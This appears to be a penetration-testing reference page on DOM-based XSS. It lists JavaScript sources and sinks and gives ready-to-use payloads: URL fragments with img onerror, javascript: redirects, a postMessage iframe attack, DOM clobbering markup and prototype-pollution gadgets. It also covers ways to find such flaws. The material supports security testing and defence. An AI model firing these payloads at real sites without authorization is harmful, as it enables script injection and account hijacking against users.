# DOM-Based XSS

The bug lives entirely in client-side JavaScript: a **source** of attacker-controllable
data flows to a dangerous **sink** without sanitization. The server may never see the
payload (e.g. it rides in the URL `#fragment`, which browsers don't transmit). You find
these by reading JS and tracing taint, not by grepping HTTP responses.

---

## Sources (where attacker data enters JS)

- `location`, `location.href`, `location.search`, `location.hash`, `location.pathname`
- `document.URL`, `document.documentURI`, `document.baseURI`
- `document.referrer`
- `window.name` (persists across navigations; attacker sets it from an opener)
- `document.cookie` (if another vector sets it)
- `postMessage` event `data` (cross-origin — see below)
- `localStorage` / `sessionStorage` / IndexedDB values
- `history.state` / `history.pushState` data
- `XMLHttpRequest`/`fetch` responses whose URL or content you influence (incl. JSONP,
  CORS-reflected)
- WebSocket / EventSource messages
- Form field values read by script before submit

## Sinks (where data becomes code/markup)

**HTML-parsing sinks** (markup → DOM; `<script>` won't auto-run here but `<img
onerror>`/`<svg onload>` will):
- `element.innerHTML`, `.outerHTML`
- `element.insertAdjacentHTML`
- `document.write`, `document.writeln`
- `DOMParser.parseFromString` (then inserted)
- `Range.createContextualFragment`
- jQuery: `.html()`, `.append()`, `.prepend()`, `.before()`, `.after()`,
  `.replaceWith()`, `.wrap()`, `$(htmlString)`, `$.parseHTML()`

**JS-execution sinks** (string → code):
- `eval`, `Function`, `setTimeout(str)`, `setInterval(str)`, `execScript`
- `setAttribute('on…', …)`, inline handler assignment
- `location = …` / `.href = 'javascript:…'` / `.assign`/`.replace` with a JS URL
- `window.open('javascript:…')`
- `script.src` / `script.text` / dynamic `import()`
- `a.href`/`iframe.src`/`form.action`/`button.formaction` set to `javascript:` or
  attacker URL
- `el.srcdoc`
- Template engines fed raw input (`06`→`08` CSTI)

**Trusted-Types note:** if the page enforces `Trusted Types` (CSP `require-trusted-
types-for 'script'`), many of these sinks throw unless the value passes a policy —
a strong mitigation; look for a weak/`default` policy to abuse.

---

## Exploitation patterns

**Hash/param → `innerHTML`:**
```js
// vulnerable: document.getElementById('out').innerHTML = location.hash.slice(1)
```
```
https://site/page#<img src=x onerror=alert(document.domain)>
```

**Param → `document.write`:**
```
https://site/?q=</p><svg onload=alert(1)>
```

**Param → `eval`/JSON config:**
```
https://site/?cfg=});alert(1);//
```

**jQuery selector sink** (`$(location.hash)` historically parsed `#<html>` as HTML):
```
#<img src=x onerror=alert(1)>
```

**`location.href = 'javascript:'` from a param:**
```
?returnUrl=javascript:alert(1)
```

---

## postMessage XSS

A `message` listener that (a) doesn't verify `event.origin`, or verifies it loosely
(`indexOf('trusted')`, `endsWith` without anchor), and (b) writes `event.data` to a
sink.

1. Find handlers: search JS for `addEventListener('message'` / `onmessage`.
2. Check the origin validation — missing, regex-weak, or `*` postMessage.
3. Host a page that opens/frames the target and posts a payload:
```html
<iframe src="https://target/widget" onload="this.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>','*')"></iframe>
```
⚑ Weak checks to exploit: `origin.indexOf('target.com')>-1` (matches
`target.com.evil.com`), missing anchors, `startsWith` on a controllable prefix.

---

## DOM Clobbering

When script injection is blocked but **HTML attribute injection** is allowed, overwrite
JS variables/DOM lookups using `id`/`name` attributes. The DOM exposes named elements
as `window.<name>` and `document.<name>`, and `form.<input-name>`.

- Overwrite a config the app reads into a sink:
```html
<a id=config></a><a id=config name=url href="javascript:alert(1)">
<!-- app does: location = config.url  (or similar) -->
```
- `HTMLCollection` + `name` to build nested objects: `config.url.value` etc.
- Clobber `document.currentScript`, `window.onload`, library globals.
- Chains well with mXSS and with libraries that trust `document.getElementById`
  results.

---

## Prototype pollution → DOM XSS

If a client-side merge/parse is pollutable (`Object.prototype`), set a **gadget**
property that a library later reads into a sink:
```
?__proto__[innerHTML]=<img/src/onerror=alert(1)>
?__proto__[src]=data:,alert(1)
?constructor[prototype][srcdoc]=<script>alert(1)</script>
```
Common gadgets: jQuery `$.extend`/`$()` options, template configs, sanitizer config
(`ALLOWED_*`), router options. (Deep treatment belongs to the `prototype-pollution`
skill; here it's the XSS payoff.)

---

## Finding DOM XSS efficiently

1. **Burp DOM Invader** (built into Burp's embedded browser): auto-taints sources,
   flags flows to sinks, has a canary + "inject" helpers, and covers postMessage and
   prototype pollution.
2. **Manual JS review:** search for the sink list above; backtrack each to see if a
   source reaches it unsanitized.
3. **DevTools breakpoints:** "Break on → Subtree/attribute modifications" on the target
   node; or set a conditional breakpoint / monkeypatch:
   ```js
   // paste in console to catch sink writes
   ;['innerHTML','outerHTML'].forEach(p=>{const d=Object.getOwnPropertyDescriptor(Element.prototype,p);Object.defineProperty(Element.prototype,p,{set(v){console.trace('SINK',p,v);return d.set.call(this,v)}})});
   ```
4. **Source maps / beautify** minified bundles; grep for `location`, `hash`,
   `postMessage`, `innerHTML`, `eval`.
5. Test with a **harmless canary in the fragment** first (`#zqx<u>test`) and watch the
   DOM for your markup appearing un-encoded.
